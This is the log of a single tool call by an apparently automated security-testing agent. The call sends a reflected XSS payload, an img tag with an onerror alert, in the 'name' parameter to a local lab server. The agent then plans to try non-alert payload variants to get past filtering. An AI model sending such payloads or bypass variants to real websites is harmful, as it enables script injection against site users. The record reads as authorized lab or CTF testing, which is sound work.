# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, fallback to do_http_request if batch fails","directly_call_identifier":"page_get_name_xss_bypass","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32826","concurrent":5,"delay-seconds":0,"https":"auto","keyword":"XSS","max-body-size":8192,"method":"GET","paths":"/page","query-params":"name=\u003cimg src=x onerror=alert('XSS')\u003e","redirect-times":3,"timeout":10},"next_movements":[{"id":"post_name_xss_test","op":"doing"},{"content":"重新验证GET /page?name=非alert变体payload是否反射到响应体","id":"get_name_reflect_check","op":"add"}]}
```

